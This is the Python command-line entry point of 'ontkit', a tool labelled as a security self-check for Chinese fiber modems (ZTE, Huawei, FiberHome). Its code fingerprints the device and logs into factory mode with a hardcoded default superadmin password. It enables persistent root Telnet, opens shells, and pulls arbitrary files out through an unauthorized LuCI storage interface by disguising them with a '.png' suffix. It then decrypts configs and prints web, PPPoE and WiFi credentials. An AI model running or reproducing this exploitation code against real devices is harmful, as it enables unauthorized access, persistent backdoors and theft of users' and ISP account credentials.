# -*- coding: utf-8 -*-
"""命令行入口：probe / zte / huawei。"""
import argparse
import hashlib
import re
import socket
import sys

from .core import Http, Telnet, log


def tcp_open(host, port, timeout=2):
    s = socket.socket()
    s.settimeout(timeout)
    try:
        s.connect((host, port))
        return True
    except Exception:
        return False
    finally:
        s.close()


# ─────────────────────────── probe ───────────────────────────
def cmd_probe(a):
    log("INFO", "探测 %s" % a.host)
    found = []
    for port in (80, 8080, 443):
        if tcp_open(a.host, port):
            found.append(port)
            log("PROBE", "端口 %d 开放" % port)
    if not found:
        log("WARN", "80/8080/443 均不可达，检查网线或 IP")
        return 2

    verdict = []
    for port in [p for p in found if p != 443]:
        try:
            scheme = "http"
            base = "%s://%s:%d" % (scheme, a.host, port)
            h = Http(base)
            body, st = h.get("/")
        except Exception as e:
            log("WARN", "%d 端口 HTTP 异常：%s" % (port, e))
            continue
        title = re.search(r"<title>([^<]*)</title>", body, re.I)
        log("HTTP", ":%d → %d  title=%s  size=%d" % (port, st, title.group(1) if title else "-", len(body)))
        low = body.lower()
        if "getpage.gch" in low or "frm_logintoken" in low:
            verdict.append("zte(.gch)")
            log("DATA", "  特征：中兴 .gch 框架")
        if "ssmp" in low:
            verdict.append("huawei(ssmp)")
            log("DATA", "  特征：华为 ssmp 框架")
        if "unionman" in low:
            verdict.append("unionman")
        if "fiberhome" in low or "fhdata" in low:
            verdict.append("fiberhome")
        if "/cgi-bin/luci/" in low or "luci-static" in low:
            verdict.append("zte(luci)")
            log("DATA", "  特征：中兴 LuCI 管理面（非 .gch）")
        try:
            wf, wst = h.post("/webFac", "SendSq.gch", raw=False)
            log("DATA", "  /webFac → %s" % wst)
            if wst in (200, 400):
                verdict.append("zte-factory")
        except Exception:
            pass

    family = "unknown"
    if any("zte" in v for v in verdict):
        family = "zte"
    elif any("huawei" in v for v in verdict):
        family = "huawei"
    elif any("fiberhome" in v for v in verdict):
        family = "fiberhome"
    log("INFO", "判定家族：%s" % family)
    if family == "unknown":
        log("WARN", "未匹配到已知光猫框架：可能是路由器、或非常规定制的固件")
        log("INFO", "可以手工试一遍：python3 -m ontkit zte -H %s -p 8080 --mode factory" % a.host)
    elif "zte(luci)" in verdict:
        log("INFO", "下一步：python3 -m ontkit luci -H %s -u useradmin -P '贴纸密码' --extract" % a.host)
    else:
        log("INFO", "下一步：python3 -m ontkit %s -H %s" % (family, a.host))
    return 0


# ─────────────────────────── zte ───────────────────────────
def cmd_zte(a):
    from . import zte_factory, zte_web

    log("INFO", "中兴系流程  目标 %s:%d" % (a.host, a.port))

    telnet_user = telnet_pw = None
    if a.mode in ("factory", "both"):
        try:
            f = zte_factory.Factory(a.host, a.port, a.factory_user, a.factory_pass)
            macs = _local_macs()
            telnet_user, telnet_pw = f.run(macs)
        except Exception as e:
            log("WARN", "工厂模式失败：%s" % e)
            if a.mode == "factory":
                return 3

    if a.mode in ("web", "both"):
        w = zte_web.ZteWeb(a.host, a.port, a.user, a.password)
        if w.login():
            pages = w.pages()
            log("DATA", "枚举页面 %d 个" % len(pages))
            for p in pages[: a.limit or len(pages)]:
                body = w.page(p)
                if body:
                    vals = w.values(body)
                    log("DATA", "%-40s values=%d rows=%d" % (p, len(vals), len(w.rows(body))))

    if telnet_user and a.enable_telnet:
        try:
            zte_factory.enable_permanent_telnet(a.host, telnet_user, telnet_pw, a.telnet_port)
            log("INFO", "已写入 TelnetCfg（root/Zte521，开机自启）")
        except Exception as e:
            log("WARN", "永久 Telnet 失败：%s" % e)

    if telnet_user and a.extract:
        t = Telnet(a.host, a.telnet_port)
        if t.login(telnet_user, [telnet_pw]):
            log("AUTH", "Telnet 登录成功")
            if zte_web.decrypt_config(t):
                zte_web.extract_credentials(t)
            t.close()
        else:
            log("WARN", "Telnet 登录失败")
    return 0


# ─────────────────────────── fiberhome ───────────────────────────
def cmd_fiberhome(a):
    from . import fiberhome

    mac = a.mac
    if not mac:
        mac = input("光猫 MAC（背面标签，如 AA:BB:CC:DD:EE:FF）: ").strip()
    fh = fiberhome.FiberHome(a.host, a.port)
    try:
        name, pwd = fh.run(mac) or (None, None)
    except Exception as e:
        log("WARN", "%s: %s" % (e.__class__.__name__, e))
        return 1
    if pwd:
        log("INFO", "超管账号：%s  密码：%s" % (name or "telecomadmin", pwd))
        return 0
    return 4


# ─────────────────────────── huawei ───────────────────────────
def cmd_huawei(a):
    from . import huawei

    log("INFO", "华为系流程  目标 %s:%d" % (a.host, a.port))
    w = huawei.HuaweiWeb(a.host, a.port)
    w.fingerprint()

    got = None
    if a.user and a.password:
        if w.login(a.user, a.password):
            got = (a.user, a.password)
    if not got and a.mode in ("web", "both"):
        got = w.try_default_accounts()
    if not got:
        log("WARN", "Web 未登录成功，后续步骤可能受限")

    if a.mode in ("web", "both"):
        w.enable_telnet()

    if a.mode in ("telnet", "both"):
        t = huawei.telnet_shell(a.host)
        if t:
            log("SHELL", "id → %s" % t.run("id"))
            t.close()
        else:
            log("WARN", "Telnet 未开放或凭据不符")
            print(huawei.SU_HINT)
    return 0


# ─────────────────────────── luci ───────────────────────────
def cmd_luci(a):
    from . import zte_luci

    pw = a.password
    if not pw:
        import getpass
        pw = getpass.getpass("LuCI 密码（不回显）: ")

    c = zte_luci.ZteLuci(a.host, a.port, a.luci_port, a.timeout)
    if not c.login(a.user, pw):
        log("WARN", "LuCI 登录失败：检查账号权限与 --luci-port")
        return 4
    if not c.token():
        log("WARN", "登录成功但未取到 storage token，接口可能不在默认路径")
        return 4

    if a.docroot:
        d = c.find_docroot()
        log("DATA", "docroot = %s" % (d or "未命中"))
        return 0 if d else 6

    rc = 0
    for p in a.cat:
        try:
            raw = c.exfiltrate(p, keep=a.keep_copy, suffix=a.suffix)
        except zte_luci.ZteLuciError as e:
            log("WARN", "%s: %s" % (p, e))
            rc = 6
            continue
        if raw is None:
            rc = 7
            continue
        log("DATA", "%s size=%d sha256=%s"
            % (p, len(raw), hashlib.sha256(raw).hexdigest()[:16]))
        if not a.no_decode and p.endswith(".xml"):
            try:
                creds = zte_luci.ZteLuci.extract_credentials(zte_luci.ZteLuci.decode_cfg(raw))
                for line in zte_luci.ZteLuci.summarize(creds):
                    log("DATA", "  " + line)
            except ValueError as e:
                log("WARN", "  解包失败：%s" % e)

    if a.extract:
        got = None
        for p in zte_luci.CFG_CANDIDATES:
            try:
                raw = c.exfiltrate(p, keep=a.keep_copy, suffix=a.suffix)
            except zte_luci.ZteLuciError as e:
                log("WARN", "%s: %s" % (p, e))
                return 6
            if raw:
                got = (p, raw)
                break
        if not got:
            log("WARN", "候选配置文件均未外带成功")
            return 7
        try:
            xml = zte_luci.ZteLuci.decode_cfg(got[1])
        except ValueError as e:
            log("WARN", "%s 解包失败：%s" % (got[0], e))
            return 5
        creds = zte_luci.ZteLuci.extract_credentials(xml)
        for line in zte_luci.ZteLuci.summarize(creds):
            log("DATA", line)
        for row in creds.get("web", []):
            log("DATA", "  web  %s / %s" % (row.get("Name") or row.get("User", "?"),
                                            row.get("Pass", "***")))
        for row in creds.get("pppoe", []):
            log("DATA", "  pppoe %s / %s" % (row.get("UserName", "?"), row.get("Password", "***")))
        for row in creds.get("wifi", []):
            log("DATA", "  wifi  %s / %s" % (row.get("ESSID", "?"), row.get("KeyPassphrase", "***")))
    return rc


def _local_macs():
    """尽量拿到本机网卡 MAC；Linux 用 ioctl，其它平台退到 uuid.getnode()。"""
    macs = []
    try:
        import fcntl
        import struct
        for name in ("wlan0", "eth0", "enp0s3", "enp0s8"):
            try:
                sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                info = fcntl.ioctl(sk.fileno(), 0x8927, struct.pack("256s", name.encode()[:15]))
                mac = bytes(info[18:24])
                sk.close()
                if len(mac) == 6 and mac != b"\x00" * 6:
                    macs.append(mac)
            except Exception:
                continue
    except ImportError:
        pass          # Windows / macOS 没有 fcntl
    if not macs:
        try:
            import uuid
            node = uuid.getnode()
            mac = node.to_bytes(6, "big")
            if mac != b"\x00" * 6:
                macs.append(mac)
                log("WARN", "未能枚举网卡，使用 uuid.getnode() 猜测 MAC（可能不是面对光猫的网卡）")
        except Exception:
            pass
    return macs or [bytes.fromhex("000729553557")]


# ─────────────────────────── main ───────────────────────────
def main(argv=None):
    ap = argparse.ArgumentParser(prog="ontkit", description="多厂商光猫安全自查工具")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("probe", help="识别设备固件家族")
    p.add_argument("-H", "--host", required=True)
    p.set_defaults(func=cmd_probe)

    z = sub.add_parser("zte", help="中兴系：开 Telnet / 抓配置 / 提凭据")
    z.add_argument("-H", "--host", required=True)
    z.add_argument("-p", "--port", type=int, default=8080)
    z.add_argument("-u", "--user", default="user", help="Web 普通账号")
    z.add_argument("-P", "--password", default="", help="Web 密码")
    z.add_argument("--factory-user", default="telecomadmin")
    z.add_argument("--factory-pass", default="nE7jA%5m")
    z.add_argument("--mode", choices=["factory", "web", "both"], default="both")
    z.add_argument("--limit", type=int, default=0)
    z.add_argument("--telnet-port", type=int, default=23)
    z.add_argument("--enable-telnet", action="store_true", help="写入 TelnetCfg 使 Telnet 自启")
    z.add_argument("--extract", action="store_true", help="解密配置并提取凭据")
    z.set_defaults(func=cmd_zte)

    fh = sub.add_parser("fiberhome", help="烽火系：用 MAC 开 Telnet 并读超密")
    fh.add_argument("-H", "--host", required=True)
    fh.add_argument("-p", "--port", type=int, default=8080)
    fh.add_argument("-m", "--mac", default=None, help="设备 MAC，省略则交互输入")
    fh.set_defaults(func=cmd_fiberhome)

    h = sub.add_parser("huawei", help="华为系：登录 / 开 Telnet / shell")
    h.add_argument("-H", "--host", required=True)
    h.add_argument("-p", "--port", type=int, default=80)
    h.add_argument("-u", "--user", default=None)
    h.add_argument("-P", "--password", default=None)
    h.add_argument("--mode", choices=["web", "telnet", "both"], default="both")
    h.set_defaults(func=cmd_huawei)

    lu = sub.add_parser("luci", aliases=["zte_luci"],
                        help="中兴 LuCI 分支：存储接口越权外带 + 配置解包")
    lu.add_argument("-H", "--host", required=True)
    lu.add_argument("-p", "--port", type=int, default=8080, help="门户/静态服务端口")
    lu.add_argument("--luci-port", type=int, default=80, help="LuCI 管理面端口")
    lu.add_argument("-u", "--user", default="useradmin")
    lu.add_argument("-P", "--password", default="", help="为空则交互输入")
    lu.add_argument("--cat", action="append", default=[], help="外带指定绝对路径文件，可重复")
    lu.add_argument("--extract", action="store_true", help="外带候选配置并解包提凭据")
    lu.add_argument("--no-decode", action="store_true")
    lu.add_argument("--docroot", action="store_true", help="只做 docroot BFS 定位")
    lu.add_argument("--keep-copy", action="store_true", help="不清理 docroot 副本（排障用）")
    lu.add_argument("--suffix", default=".png", help="rename 使用的白名单后缀")
    lu.add_argument("--timeout", type=int, default=8)
    lu.set_defaults(func=cmd_luci)

    a = ap.parse_args(argv)
    return a.func(a)


if __name__ == "__main__":
    sys.exit(main())
